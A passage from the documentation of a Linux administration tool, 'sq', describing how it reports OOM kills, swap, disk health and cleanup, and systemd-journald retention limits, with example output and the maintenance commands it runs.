    - The path is read from the left, because a container or a machine can have services of its own. `/lxc.payload.web1/system.slice/nginx.service` is `nginx.service in LXC container web1`: this server's own `nginx.service` has nothing to do with it, and no command for that one is printed. The same goes for `/lxc/<id>/…` (Proxmox), `machine.slice/…` (systemd-nspawn, virtual machines), Podman's `libpod-<id>.scope`, and a Docker container that runs systemd or another Docker. A limit that was set inside such a container is marked `(set inside container box)`: `docker update` would change another one.
    - `…/docker-<id>.scope` (or `/docker/<id>` with the cgroupfs driver) is a container. `docker inspect`, asked once for all containers, gives its name, compose file / service, state, and the limit it has now; or `container <id> (removed since)`. While Docker is down or refuses this user, it is `container <id> (Docker could not be asked)`, and the commands name it by its id.
    - `kubepods…/…pod<uid>…` is a Kubernetes pod: `pod shop/web-7d4b9c6f5-x2x7k`, from the folder of its logs in `/var/log/pods`, or `pod <uid>` when that is gone. Its limit is raised where the pod is defined (`resources.limits.memory`).
    - The same below a `user-<uid>.slice` is a container of that user's rootless Docker: `container <id> in the own Docker of <user>`.
    - `…/<unit>.service` is a systemd service. `systemctl show <unit> -p LoadState -p MemoryMax` and `is-active` give its state and the limit it has now. A unit that no longer exists (`LoadState=not-found`) is shown as `<unit> (removed since)`, and gets no `systemctl` advice.
    - `…/user-<uid>.slice/…` is a login session of that user.
    - **What gets a new id with each start** shares one finding, or a job that is killed in every run would be a new `⚠` (and a message of `sq linux watch`) every few minutes: all containers that were removed since (`docker run --rm` from cron), all pods of a Deployment, a DaemonSet or a CronJob, the containers of a `docker compose run`, a Swarm service, Podman, and units such as `run-u57.service`. An `in` line says how many there were: `6000 containers that were removed since: this is the last one`.
  - Docker's own `State.OOMKilled` isn't used: it stays `false` when the killed process isn't the container's main process (e.g. a worker under a shell).
- **The run before the last start (`show` and `review`).** After a crash every counter of the kernel starts at zero, so sq looks at how the previous run ended:
  - A shutdown or restart leaves lines of systemd (PID 1), `systemd-logind` or `systemd-shutdown` at the end of its log (`Reached target … Reboot`, `System is rebooting`, journald's own `Journal stopped`). A log that just stops is a crash, a power cut, or a hard reset.
  - When the journal does not go back that far, `last -x` is asked, where a system still has it (Debian 13 and Ubuntu 26.04 don't).
  - No earlier run is known (the first start of a cloud image, a journal in RAM): sq says nothing. Without root or the group `adm`: `not fully checked`.
  - The details name what is known about the cause: an OOM kill of the whole server in the last 10 minutes before the end, the kernel's last critical line (`BUG: …`, `Kernel panic …`), a crash report saved at the next start (`/var/lib/systemd/pstore`). Otherwise they list what it can have been.
- **Kubernetes nodes.** A kubelet does not start while swap is on, unless its configuration says `failSwapOn: false`. sq recognises a node by its service (`kubelet`, `k3s`, `k3s-agent`, `k0scontroller`, `k0sworker`, MicroK8s, `rke2-server`, `rke2-agent`) or by `/etc/kubernetes/kubelet.conf`. k3s, k0s and MicroK8s start their kubelet with swap allowed; for the others sq reads the kubelet's configuration files and command line as root.
- **`review`:**

  | Check | Result |
  | :--- | :--- |
  | Available memory under 10% **and** under 4G | `⚠` with the largest processes (`✓ memory: … available` otherwise: 8% of 256G is plenty) |
  | Memory pressure | `⚠` when programs waited for memory in 10% of the last 5 minutes or more, `·` from 1% |
  | Swap in use | How much of it is used says little: pages nobody has touched for weeks stay there on a healthy server (`✓ swap: /swapfile 2.0G (72% used by old pages, nothing waits for them)`). `·` from 90% (not with zram): the next spike only has the available RAM. `⚠` when programs read 1M per second or more back from a swap on disk while they wait for memory |
  | No swap, RAM up to 8G | `⚠`, fix: `sq linux memory update` (`·` with more RAM). In a container: `·` its memory and swap are set on the host. On a Kubernetes node: `·` no swap, as usual there |
  | Swap on a Kubernetes node whose kubelet does not start with it | `⚠` after its next restart the node is gone: turn swap off, or allow it in the kubelet's configuration |
  | A swap file that other users can open | `⚠` what programs had in memory (passwords, keys) is in it, fix: `sudo chmod 600 <file>` |
  | `/swapfile` exists but is switched off, or is not a swap file | `·` with what to do |
  | `vm.swappiness` (with swap) | `·`, suggesting 10 when it's above 30; with zram, suggesting 60 or more when it's below 60. In a container: `(the host's setting)` |
  | `/swapfile` is on now but not in `/etc/fstab` | `⚠` after a reboot the server runs without swap, fix: `sq linux memory update` (it adds the line). Another swap file that isn't in fstab, nor a systemd `.swap` unit, is `·` |
  | A sysctl file read after sq's sets `vm.swappiness` to something else | `⚠` naming the file: it has the last word at boot |
  | The server went down without a clean shutdown | `⚠` when it was started again in the last 7 days, `·` up to 30 days, nothing after that. `✓ last start … after a clean shutdown` otherwise |
  | OOM kills since boot and in the run before | one finding per process, place and reason (newest first, at most 3 with details, at most 20 of the last 7 days by name and the rest as a number): `⚠` when the last one was in the last 7 days, `·` before. `✓ no OOM kills since boot (4 days ago), and none in the run before it` |
  | OOM kills counted but not in the journal | `⚠` pointing to `sudo dmesg -T` (journal rotated, or no journald on this system) or `sudo journalctl -k` (no root); `·` for the older part when only some are missing. In a container: `⚠` the report is in the kernel log, which the host keeps (`dmesg -T` there) |

  Each finding explains itself in indented lines. For example:

  ```
  ⚠ the server went down without a clean shutdown on 2026-12-20 03:11: its log just stops there
      it was started again on 2026-12-20 03:14 (4 days ago); the last lines before that: sudo journalctl -b -1 -e
      memory had run out shortly before: the kernel killed java at 2026-12-20 03:09
  ⚠ OOM kill 2026-12-13 08:18 (8 min ago): tail (pid 8722, using 30.4M) was killed because container e2e-oom hit its memory limit (32.0M)
      now  exited: docker start e2e-oom
      fix  raise the limit, e.g. to 64M: docker update --memory 64m --memory-swap 128m e2e-oom
           or make tail use less memory
  · OOM kill 2026-12-01 03:12 (12 days ago): the server ran out of memory and the kernel killed java (pid 4321, using 9.8G) in container app (compose: /srv/app/compose.yml, service app)
      now  running
      why  RAM was full and there was no swap then (2.0G of swap is on now)
      fix  cap container app so it can't take the whole server, e.g. at 12G (¾ of RAM): mem_limit: 12g (or deploy.resources.limits.memory, if the file uses that) for service app in /srv/app/compose.yml
           then in /srv/app: docker compose up -d --no-deps app (volumes stay, files written inside the container are lost)
           (right away, until the container is created again: docker update --memory 12g --memory-swap 24g app)
           or make java use less memory: lower the JVM heap (-Xmx, or -XX:MaxRAMPercentage)
  ```

  - **`now`:** the container's or service's state, with the command that starts it again when it's down.
  - **`with`:** the other processes that went at the same moment (`npm, php-fpm ×2`).
  - **A limit was hit.** sq compares the limit of the kill with the one in force now and with the server's RAM:
    - The limit was raised or removed since: `nothing to do unless it is killed again`.
    - Otherwise raise it to twice its size, capped at ¾ of RAM: `docker update --memory <2×> --memory-swap <4×> <name>`, or with compose `mem_limit` in the file plus `docker compose up -d --no-deps <service>` (`deploy.resources.limits.memory` where the file uses that: compose refuses a file that sets both). A service gets `sudo systemctl set-property <unit> MemoryMax=<2×>`, which persists.
    - The limit is most of the server's RAM already: raising it can't help, so the advice is to make the program use less or to move to a larger server.
    - Or make the program use less. Hints for `java` (`-Xmx`), `node` (`--max-old-space-size`), `postgres` (`shared_buffers` / `work_mem` / `max_connections`), `mysqld` / `mariadbd` (`innodb_buffer_pool_size`), `redis-server` (`maxmemory`), `php-fpm*` (`pm.max_children`).
  - **The server ran out:**
    - `why` says whether there was swap then (`Total swap`) and now.
    - With no swap now, the fix is to add it: `sq linux memory update`, also on the `fix:` line (not in a container, and not on a Kubernetes node).
    - The OOM killer picks the biggest process, so the advice caps that container or service at ¾ of RAM (same commands as above). When it has a limit already, or held only part of the RAM, the memory went elsewhere: `sq linux memory lists the largest processes: limit them, or add RAM`.
  - Sizes are rounded up to 64M, or to whole gigabytes from 4G (`64m`, `1536m`, `12g`).
- **`update [--swap <size>|-] [--swappiness 0-200]`:**
  - **Refused in a container** (LXC, Docker): swap and `vm.swappiness` belong to its host.
  - **Kubernetes nodes:** when the kubelet does not start with swap on (or that can't be read), sq adds no swap, and `--swap 2G` is refused: allow it in the kubelet first. Where the kubelet does (k3s, k0s, MicroK8s), sq asks, and `-` (no swap) is the default: pods get none of it unless the kubelet is told to give them some.
  - **Swapfile,** only when no swap is on (default `2G`; `-` skips):
    1. `sudo sh -c 'umask 077 && fallocate -l <bytes> /swapfile'` on ext4, `dd` instead of `fallocate` on other filesystems (XFS and older kernels reject fallocated swapfiles). What programs have in memory ends up in this file, so it is root's alone from its first moment, not only after a `chmod`.
    2. `chmod 600`, `mkswap`, `swapon`.
    3. `/swapfile none swap sw 0 0` added to `/etc/fstab` unless a line for it is there. The line is **appended** by a small root script, after a copy to `fstab.sq-bak`: nothing that is in the file passes through sq, so a file it could not read completely can never be written back shorter. A missing final newline is added first.

    Refused on btrfs / zfs (a swapfile there needs special setup), under 64M, and when it would leave less than 1G free on `/`.

    **A step that fails undoes itself:** when a step fails on a file sq just created (`swapon` on a filesystem that doesn't take swapfiles), sq removes it and says `removed the unfinished /swapfile: nothing changed`. A `/swapfile` that was there before is never deleted. If only the fstab step fails, swap stays on and sq prints the line to add by hand.
  - **Swap is on but not in `/etc/fstab`:** the update only adds the line.
  - **`vm.swappiness`,** asked when swap is or will be on: written to `/etc/sysctl.d/90-sq-memory.conf` and applied with `sysctl -w`. The default is 10, or the drop-in's value. With zram it is the value in force, at least 60: swap in compressed RAM is fast and there to be used, so a low value only leaves it idle. More than 100 needs Linux 5.8. Afterwards sq reads the boot order again and warns when a later sysctl file would set another value at the next boot.

---

## 11. Topic: `disk`

How full the filesystems are and when they will be, whether the disks below them are healthy, and what can be deleted.

### `sq linux disk` / `show`

- **Local filesystems** from `df -PTkl` / `df -Pil`, with size, used, free, use%, and inode use%. `df` runs as root when that works: root reaches mount points below a directory your login user can't enter, which `df` otherwise leaves out. Next to the type, `read-only` marks a filesystem that is mounted so on purpose; `READ-ONLY` and `can't be read` mark one in trouble.
- **Network shares** (NFS, CIFS) are not listed (`-l`): their space is the other server's, and a share whose server is gone makes `df` hang. `df` is given 15 s at most (`timeout 15 df …`).
- **Skipped:** pseudo filesystems, images nobody can write to (mounted ISO and squashfs files, snaps: always "100% full"), container overlays except `/`, the mounts Docker makes for a container or an image layer (`/var/lib/docker/overlay2/…`, `containers/…`), bind mounts of the same device (the shortest mount path is kept), and bind-mounted files. A disk mounted elsewhere below `/var/lib/docker` (`volumes`) is a real filesystem and stays.
- **Health:** one line for each thing `review` finds out about the disks themselves (below), and for every filesystem that grows steadily: `· /var grew by 1.2G a day over the last 21 days: full in about 40 days at this pace`.
- **Space users:** journal, apt cache, unused packages, `/var/log`, rotated logs, core dumps (`/var/lib/systemd/coredump`), and Docker (`docker system df` per type: total, reclaimable = unused images + stopped containers + build cache, and unused volumes listed separately).
- **Rotated logs** are the files under `/var/log` named `*.gz`, `*.xz`, `*.zst`, `*.bz2`, `*.1` … `*.99`, `*-YYYYMMDD`, or `*.old` that did not change in the last 24 hours: some programs give such a name to the file they are writing (`access.log.2026.12.25`, `log.192.0.2.15`). Never counted or deleted: the audit trail (`/var/log/audit`, `/var/log/account`), the journal (`/var/log/journal`), and the history of who logged in and who used sudo (`auth.log*`, `secure*`, `wtmp*`, `btmp*`, `lastlog*`, `faillog*`, `sudo*`, `/var/log/sudo-io`): a break-in that is noticed weeks later is looked up in exactly those files. Other filesystems mounted below `/var/log` aren't entered (`-xdev`). The size of a folder is `unknown` when it takes more than 20 s: a network share below it whose server is gone.
- **Unused images** aren't taken from Docker's `RECLAIMABLE` column. Before Docker 29, that column counts every layer that images share (a common base such as debian or alpine) as reclaimable, even when only images in use share it. `docker system prune -a` then frees 0B while `docker system df` keeps showing GBs. sq adds up the `UniqueSize` of the images no container uses (`docker system df -v --format '{{json .}}'`), which is exactly what a prune frees in the usual case. A layer shared only by unused images is freed too but not counted, so the figure is a lower bound: it never promises space a prune can't free.

### `sq linux disk review`

| Check | Result |
| :--- | :--- |
| Space used on a filesystem | `✓`, `⚠` from 80%, `✗` from 90%, with the command that shows what fills it |
| Inodes | `⚠` from 80% (`many small files`), `✗` from 90% (`too many small files (new files fail with "No space left on device")`), with the command that shows where they are |
| Growth | `⚠` when a filesystem is full in less than 30 days at the pace of the last weeks |
| Read-only | `✗` the kernel stopped writing to it after an error, or it is mounted read-only although `/etc/fstab` does not ask for it. `✓ … % used, mounted read-only` when it is meant to be |
| Can't be read | `✗` the kernel shut the filesystem down after an error (`Input/output error`), or its disk is gone while it is still mounted |
| Damage in a filesystem that still works | `✗` found in the last 7 days, `⚠` when it is older and was not repaired |
| Disk errors | `✗` failed reads or writes in the last 7 days, or 3 resets and more; `⚠` for 1 or 2 resets. `✓ no disk errors in the kernel log since …` |
| RAID (`/proc/mdstat`) | `✗` an array that misses a disk, or does not run; `⚠` one that is being rebuilt (with its progress) or waits for its rebuild (another array on the same disks comes first), or in which a spare took the place of a failed disk. `✓ RAID md0 (raid1): 2 of 2 disks` |
| btrfs, ZFS | `✗` btrfs without one of its disks, `⚠` errors in `btrfs device stats`; `✗` a ZFS pool that is not `ONLINE`, `⚠` one that had errors |
| SMART | `✗` a disk that says it is failing; `⚠` bad sectors, 90% of the writes it is made for used up, too hot. A disk that sleeps or gives no answer is named as not checked: what it said the last time is not over because of that |
| Deleted files that are still open | `⚠` when they take 5% of the filesystem, or it is 80% full; `·` from 500M |
| A mount that hangs | `⚠` `df gave no answer within 15s` (`findmnt -t nfs,nfs4,cifs,fuse.sshfs` shows the candidates). One below `/var/log`: its files are named as not checked after 20 s |
| apt cache over 500M, core dumps over 100M, Docker reclaimable over 1G | `⚠` when it takes a tenth of its filesystem, or that is 80% full; `·` otherwise: a cache of 600M is no weakness on a disk with 500G free |
| Docker volumes no container uses, over 100M | `·` They hold data (databases, uploads), so sq only reports them and never deletes them |
| Unused packages, rotated logs over 500M, journal over 1G | `·` |

- **What fills it** is `sudo du -xh --max-depth=2 '<mount>' | sort -h | tail -n 15`, and for inodes `sudo du --inodes -x --max-depth=2 '<mount>' | sort -n | tail -n 15`. The fix `sq linux disk clean` is offered only on `/`, `/var`, `/usr`, and `/boot`: the cleanup frees apt, logs, the journal, Docker, and old kernels, so on a data disk it has nothing to delete.
- **Read-only after an error.** ext4, btrfs and FAT stop writing when they find damage or a disk stops taking data. Programs then fail to save anything, while `df` looks as always:

  ```
  ✗ /data is read-only since 2026-12-24 08:12: the kernel stopped writing to it after an error, and programs can't save anything there
      2026-12-24 08:12 EXT4-fs error (device sdb1): ext4_journal_check_start:84: comm postgres: Detected aborted journal
      2026-12-24 08:12 EXT4-fs (sdb1): Remounting filesystem read-only
      reading still works: copy what matters to another disk first
      stop what uses it, then check it: sudo umount /data && sudo fsck -f /dev/sdb1
      after that it can be used again: sudo mount /data
  ```

  - sq sees it in the mount table: the mount says `rw`, the filesystem behind it `ro` (or `emergency_ro` / `shutdown` since Linux 6.16). From Linux 6.12 on, a stopped ext4 is still listed as `rw`: there the kernel log tells, for this run of the system and until the filesystem is unmounted and mounted again. `mount -o remount,rw` does not bring it back, whatever it logs.
  - XFS shuts down completely instead: every access ends with `Input/output error`, which is what a look at the mount point shows.
  - The repair fits the filesystem (`fsck -f`, `xfs_repair`, `fsck.vfat -a`, `btrfs scrub`). `/`, `/usr` and `/var` can't be unmounted: there the way is a restart with the provider's console open.
  - Not a finding: `ro` in `/etc/fstab`, a mount that fstab does not know or has as `noauto`, ZFS with `readonly=on`, drivers that can only read (NTFS, HFS+), and any read-only mount in a container (`docker run --read-only`, `-v x:/data:ro`).
  - The mounts are read as the whole system sees them (`/proc/1/mountinfo`), so a service that systemd shields from the disk (`ProtectSystem=`) does not take its own view for the server's.
- **Disk errors and damage** come from the kernel log: the journal of the last 7 days (as root, or as a member of `adm` / `systemd-journal`), and what `dmesg` still has from before the journal's first line.
  - Failed reads and writes (`I/O error, dev sda, …`, `critical medium error`, `Buffer I/O error`, an NVMe or SATA disk that was switched off) and resets (`nvme nvme0: I/O … timeout`, `ata1.00: exception`, `COMRESET failed`) are counted per disk, with the last line, the mounts on that disk, and what to do. On a virtual machine that is to ask the provider: the disk is theirs.
  - One incident is one finding: the volume or the array on top of a failing disk reports the same error again. Errors that **only** the volume had are the volume's (`volume vg0-data (dm-0) had 3 failed read(s) or write(s)`): a thin pool that is full, an array that stopped. Its disks are not blamed.
  - Left out: an empty DVD or floppy drive, a card reader without a card, files mounted as a device, a disk that does not know a command like TRIM. A disk that had errors and is not attached any more is a `·`.
  - ext4 also counts its errors in the filesystem itself (`/sys/fs/ext4/<device>`): that survives a restart and a log that is gone, until a check repairs it. For XFS, btrfs and FAT only the log knows.
- **SMART** is read only on real hardware (`systemd-detect-virt`), never on a virtual disk, with `smartctl -n standby -H -A -j` as root, so a sleeping disk stays asleep. Without `smartctl`, one `·` line says how to install it, unless no disk there could answer (an SD card has no SMART). The bad sectors that count: sectors it can't read now, reads it gave up on, media errors of an NVMe disk, or 10 and more replaced ones.
- **Deleted files that are still open** explain "`df` says full, `du` finds nothing": a program that keeps a deleted log open keeps its space. As root, sq looks at the open files of all processes (`/proc/<pid>/fd`) and names the service or container, how much it holds on which filesystem, the largest file, and the way out: `sudo systemctl restart nginx.service`, `docker restart app`. Files inside a container count for the disk of the host they are on.
- **Growth.** `sq linux watch` notes once a day how full every filesystem is, in `/var/lib/sq/disk-usage.log` (`time mount used size`, 90 days). From a week of notes on, sq draws a line through the last 30 days since the last big cleanup. It says when the disk is full only if the line fits (steady growth, still going on in the last days): a single large file, a cleanup, or ups and downs say nothing about next week. For example `⚠ /var is full in about 12 days at this pace: it grew by 1.4G a day over the last 21 days, 17.2G free`. On a filesystem that is 80% full already, the same sentence stands below that finding.
- **What could not be read** is said in one line (`could not be read without root: disk errors in the kernel log, …`), and the summary says `not fully checked`. The same line names the ZFS pools when `zpool status` gives no answer within 15 s, and btrfs when one of its filesystems gave no error counters. In a container, disk errors, RAID and SMART are its host's (`·`).

### `sq linux disk clean`

Asks only about steps that have something to free. A step named by a flag that has under 1M to free is skipped with a line saying so (`· --rotated-logs: less than 1M to free there, skipped`), never silently.

| Flag | Command | Default |
| :--- | :--- | :--- |
| `--apt-cache` | `apt-get clean` | yes |
| `--autoremove` | `apt-get autoremove -y`, without a purge: the same step as in `sq linux updates clean`. The packages are listed first. What holds data or is in use here (Docker, a database, a library a running program has loaded) is marked as wanted (`apt-mark manual`) instead of removed. When the list has changed since, or another package tool is still at work after 2 minutes, nothing is removed, sq says so, and the exit code is 1. The other steps run | yes |
| `--journal <size>` | `journalctl --vacuum-size=<size>`: the oldest files of the system log go, the newest lines stay (never `--rotate`; see `journal`). Which lines go is shown before anything runs | its limit, or the size `sq linux journal` suggests for this disk; `-` when it is no bigger than that |
| `--rotated-logs` | `find /var/log -xdev -type f -mmin +1440 … -delete`: the rotated logs listed under `show` (nothing that changed in the last 24 hours, not the login and sudo history, not `/var/log/audit`, not the journal) | no |
| `--coredumps` | `find /var/lib/systemd/coredump -type f -delete` | yes |
| `--docker` | `docker system prune -a -f`: **all stopped containers with every file inside them**, unused networks (the ones made by hand are named before the question: a compose file with one as `external` fails without it), all build cache, and every image no container uses (pulled or built again when needed). Volumes are kept | no |

Before the Docker question, sq names the stopped containers that would go. What a container wrote into itself, not into a volume, is lost with it:

```
⚠ 2 stopped container(s) go with the docker step, and every file written inside them (volumes stay):
  container  image        ended
  migrate    app:1.4      2026-11-02 14:20 (52 days ago)  (compose: /srv/app/compose.yml, service migrate)
  old-db     postgres:15  never started
  to keep the files of one: docker cp <container>:/path . ; to keep one itself: docker start <container>
```

The table is printed with `--docker yes` too, also with `-y` and `--dry-run`. When Docker does not answer, sq says that the containers could not be listed.

- **Only what was named goes.** Right before the prune, sq asks for the stopped containers again. When one is there that was not in the table (it stopped while you were reading), nothing is deleted in Docker, sq names it, and the exit code is 1. The other steps run.
- **The same Docker.** The list, the sizes and the command are about one Docker: `sudo docker …` for the system's, `docker …` for a rootless one (or a rootless Podman) of your account, and never the one a context or `DOCKER_HOST` points to elsewhere: another machine, Docker Desktop, a port that ssh forwards ([which Docker](#which-docker-sq-looks-at)). The question says which one is not touched. With a rootless Docker next to the system's, `sudo sq linux disk clean` is for that one.

At the end it prints `freed <n>` per filesystem.

---

## 12. Topic: `journal` (systemd-journald)

The system log is what is left to look at when something is noticed late: a break-in, a disk that began to fail, a service that has been dying for weeks. This topic keeps it long enough for that, and small enough for the disk. By default it can grow to 10% of the filesystem (capped at 4G). It replaces the manual workflow (`sudo journalctl --disk-usage`, `--vacuum-size`, `--vacuum-time`, and editing `/etc/systemd/journald.conf` with `nano`).

**How journald deletes,** because every limit depends on it:

- Only whole files go, the oldest first, and only *archived* ones. The files being written (one for the system, one per user) stay until journald starts new ones: when they are full (an eighth of the size limit, 128M at most) or a month old (`MaxFileSec`).
- journald starts the new files and deletes old ones in **one step**. When the limits have no room for the file it has just closed, that file goes too, with **the newest lines** in it.
- `journalctl --rotate` closes the files being written by hand, and a vacuum right after it can then delete the newest lines in the same way. sq never rotates.
- The age of a file is the time of its **first** line. An age limit of 3 days also deletes the lines of this morning when they are in a file that began 3 days ago. On a quiet server, a file holds a whole month: with `MaxRetentionSec=30d` alone it is too old the moment it is closed, and the log is all but empty from one minute to the next. That is why sq writes `MaxFileSec` next to an age limit.
- For a size, systemd before 250 (Debian 11, Ubuntu 22.04) counts only the archived files, newer versions count the ones being written too.

### `sq linux journal` / `sq linux journal show`

Read-only. Prints:

- **disk usage:** from `journalctl --disk-usage` (as root or via `sudo -n`). Otherwise it is summed from `du -sk /var/log/journal /run/log/journal`, which works unprivileged because it only needs to read the directories.
- **files:** how many are archived and how many are being written, with their sizes.
- **goes back to:** the oldest line of the system log, and how long ago that is.
- **storage:** the `Storage=` value. `auto` is resolved to `persistent` when `/var/log/journal` exists and to `volatile` when it doesn't.
- **lines journald skips:** journald only reads a size written as a number plus one of `K M G T P E` in capitals (`200M`, `1.5G`), and ignores the whole line otherwise (`500MB`, `200m`, an invalid timespan), logging `Failed to parse …, ignoring`. Several numbers add up when the bigger unit comes first (`1G 500M`). sq reads values the same way, so such a line is shown as skipped, never as the value in force.
- **SystemMaxUse / SystemKeepFree / MaxRetentionSec** (and `MaxFileSec`, when it is set)**:** the **effective** values with the file each one comes from. When `SystemMaxUse` is unset, it shows the computed journald default (`10%` of the filesystem holding `/var/log/journal`, measured with `statvfs`, max `4G`).
- **config files:** every file that took part, in merge order.

The effective configuration comes from `systemd-analyze cat-config systemd/journald.conf`, so drop-ins that override the main file are taken into account. Later files override earlier ones. A line journald can't read is skipped, an empty assignment (`SystemMaxUse=`) included: what was set before it stays in force. If `systemd-analyze` is missing, `sq` reads the systemd search path itself: the first main `journald.conf` found in `/etc` → `/run` → `/usr/local/lib` → `/usr/lib`, then `journald.conf.d/*.conf` drop-ins merged by filename (a file in `/etc` overrides a file with the same name in `/run`, which overrides `/usr/local/lib`, then `/usr/lib`) and sorted by name.

### `sq linux journal review`

| Check | Result |
| :--- | :--- |
| `MaxRetentionSec` under 2 weeks | `⚠` older lines are deleted even when there is space for them, and break-ins are often noticed weeks later. Fix: `sq linux journal update --max-use 1G --max-age 90d` (the size is the one sq suggests for this server) |
| `MaxRetentionSec` of 2 weeks or more, but one file holds nearly as much time (no `MaxFileSec`, a quiet server) | `⚠` `journald deletes whole files, and one holds up to 30 days here (MaxFileSec), so one day the log is all but empty, the newest lines included`. Fix: `sq linux journal update --max-use 1G --max-age 30d` keeps the age limit and writes `MaxFileSec` next to it. When the file being written is older than the limit already, no update can save it: the finding says so, and that `--max-age 90d` keeps its lines |
| `MaxRetentionSec` of 2 weeks or more otherwise | `✓`. Not set, or `0` (off): nothing is said, it's optional |
| The journal is full and holds less than a week | `⚠` `the log holds only 4 days: that is all 200M has room for`, with the programs that write most of the newest lines, fix: `sq linux journal update --max-use <size>`. When it can't grow because the disk is nearly full, the fix is `sq linux disk clean`. Not on a server that is younger than that |
| How far back the log goes | `✓ the log goes back 41 days now, to …`; `·` under a week (a young server, or a limit that was raised a moment ago) |
| `SystemMaxUse` not set | `·` journald's default is fine while the disk has room for it. `⚠` when the journal is big (1G, or 5% of the disk) **and** the disk is short (under 2G or under a fifth of it free), fix: `sq linux journal update --max-use <size>` |
| Limit set, usage within it | `✓` |
| Limit set, usage up to a quarter above it (at least 16M) | `✓` "at the limit": journald only deletes old files when it starts a new one, and never the files being written |
| Limit set, usage further above it | `⚠`, fix: `sq linux journal clean`. `·` when only the files being written are left: journald soon starts smaller ones and deletes these, with the lines up to then. The line names the limit that keeps them |
| A line journald skips (`SystemMaxUse=500MB`) | `⚠` with the file and what was meant (`write it as 500M`), fix: `sq linux journal update`. `·` once a line of the same or a later file sets that key properly: `… so it skips the line: SystemMaxUse=200M from <file> is in force` |
| A file read after sq's drop-in sets another value (`SystemMaxUse is 50M from /etc/systemd/journald.conf.d/99-other.conf, which is read after sq's drop-in and has the last word (sq's says 200M)`) | `⚠`: change or remove the line there, then `sudo systemctl restart systemd-journald`. No fix line, because the update can't change it |
| Storage resolves to `volatile` | `·` the journal is kept in RAM (`it holds 12.0M now`, from `/run/log/journal`) and starts empty after every reboot; `SystemMaxUse` does not apply (`RuntimeMaxUse` does). To keep logs on disk: `sq linux journal update` |
| `Storage=none` | `·` journald keeps no logs at all (logins and OOM kills leave no trace to read) |
| Disk usage unknown, or the log can't be read (no root, not in `adm`) | `·`, and the summary says `not fully checked` |
| `journalctl` missing (in `sq linux review`) | `·` skipped |

Limits that an older version of sq has set (`MaxRetentionSec=3d`, `7d` or `30d`, `SystemMaxUse=200M`) keep working. The review only points out what they cost.

### `sq linux journal update [--max-use <size>] [--max-age <time>] [--persistent yes|no] [-y] [--dry-run]`

1. Prints a one-line summary (current usage, the `SystemMaxUse` state, and how far back the log goes).
2. Asks for each value:
   - **Keep the journal on disk?** (`--persistent`), only while it is **not** on disk. The default is `yes` when storage is `auto` (the directory `/var/log/journal` is just missing), and `no` when a config file says `Storage=volatile` or `none` on purpose. With the journal on disk already, the flag is ignored.
   - **`SystemMaxUse`** (`--max-use`). sq suggests 5% of the disk, at least 100M and at most 1G; more when two weeks of logs need it at this server's pace (never more than journald's own default). A limit that is set stays the default when it is at least that big, or holds two weeks. The question says what the suggestion means here: `1G is 3.1% of this 32.0G disk; at this server's pace (25.0M a day) 200M holds about 8 days, 1G holds about 40 days`.
   - **`MaxRetentionSec`** (`--max-age`, optional). The suggestion is `-` (no age limit): the size already protects the disk, so an age limit is only for a policy that says how long logs may be kept. One that is set to less than 2 weeks gets `90d` as the suggestion; a longer one stays as it is.

   `-y` never raises a limit by itself: it keeps the values that are set, and where none is set it takes the suggested size and no age limit. When the age limit it keeps is under 2 weeks, sq says so. And it never empties the log by itself: when the file being written is older than that kept limit, `MaxFileSec` is left out, because with it journald would delete the file, and the newest lines with it, today.
3. Builds the **drop-in** `/etc/systemd/journald.conf.d/90-sq.conf`:
   ```ini
   # managed by sq: `sq linux journal update` rewrites this file, delete it to revert to defaults
   [Journal]
   Storage=persistent        # only after a yes to "keep the journal on disk?"
   SystemMaxUse=1G
   MaxRetentionSec=90d       # only when a value other than '-' was given
   MaxFileSec=12d            # with it: a seventh of the age limit, unless files are shorter than that anyway
   ```
   With these two, 78 to 90 days of log are left at any time.

   When you leave the age unset (`-`) but another file sets one, the drop-in says `MaxRetentionSec=0`: leaving the line out would keep that other limit in force, and `0` switches it off.
4. If the file already has this exact content and the effective configuration already matches, prints `✓ already up to date` and stops.
5. Shows a preview of the file and the restart command. journald applies new limits the moment it starts, so sq also says which files the restart deletes: `⚠ the restart deletes 3 of 9 archived files (120.0M): system log up to 2026-12-13 09:58`. When the limit has no room for the files being written, it says that too, with the size that keeps them: `⚠ the files being written take 80.0M, and 30M has no room for them`, `To keep them: --max-use 100M`. The same goes for an age limit: `⚠ the file being written began 20 days ago, and the age limit is 14d`. journald closes that file at the next line and deletes it, so the log begins at that moment. With `--dry-run` it stops here. Otherwise it asks `write this file and restart journald now? [y/N]` (skipped with `-y`).
6. Runs `sudo -v`, then writes the file as root and runs `sudo systemctl restart systemd-journald`. When the journal moves to disk, two steps come before the restart: `sudo mkdir -p /var/log/journal` and `sudo systemd-tmpfiles --create --prefix /var/log/journal`. They give the folder the rights of the distribution; journald itself would create it for root only, and the group `adm` could no longer read the log. After the restart, `sudo journalctl --flush` moves what is in RAM to the disk. That command ends without an error even when nothing was moved (a later file says `Storage=volatile`, a full disk), so sq looks for the file on the disk before it says `✓ the journal is on disk now`.
7. Reads the effective configuration again. It warns if another file overrides the drop-in (e.g. `/etc/systemd/journald.conf.d/99-other.conf` sorts after `90-sq.conf`), followed by `a file read after sq's drop-in has the last word: change or remove the line there, then: sudo systemctl restart systemd-journald`. It then prints `show` and, if usage is still above the new limit and there are archived files to delete, suggests `sq linux journal clean`.

**Why a drop-in instead of editing `journald.conf`:** Debian ships `/etc/systemd/journald.conf` as a package conffile, so editing it can trigger conflict prompts during `apt upgrade`. The drop-in avoids that, is safe to rewrite any number of times, and deleting it reverts to the defaults (`sudo rm /etc/systemd/journald.conf.d/90-sq.conf && sudo systemctl restart systemd-journald`).

### `sq linux journal clean [--size <size>] [--max-age <time>] [-y] [--dry-run]`

Deletes the oldest files now. For a lasting limit, use `update`.

1. Prints the current disk usage and how far back the log goes.
2. Asks for the **size** (`--size`, `-` = no size limit). The default is the limit that is set, else the size `update` suggests. There is no age limit unless `--max-age` gives one (`--time` is the older name of the same option), and then no size is needed.
3. Shows the command, and in plain words which lines go and what stays. Then it confirms (`delete these log files now? [y/N]`, skipped with `-y`), runs `sudo -v` and the command:
   ```text
   will run:
     sudo journalctl --vacuum-size=500M
       · deletes 3 of 9 archived files (120.0M): system log up to 2026-12-13 09:58
       · stays: 6 archived and 2 being written, 492.0M in all
   ```
4. Prints `usage <before> → <after>, goes back … (freed <diff>)`.

When only the files being written are left and they are still bigger than the size, there is nothing to delete, and sq says so: they hold the newest lines and can't be made smaller without losing them. A limit (`sq linux journal update --max-use <size>`) helps from then on: journald writes files of an eighth of it and deletes the oldest by itself. When the limit is smaller than the files being written, those lines go soon after.

---

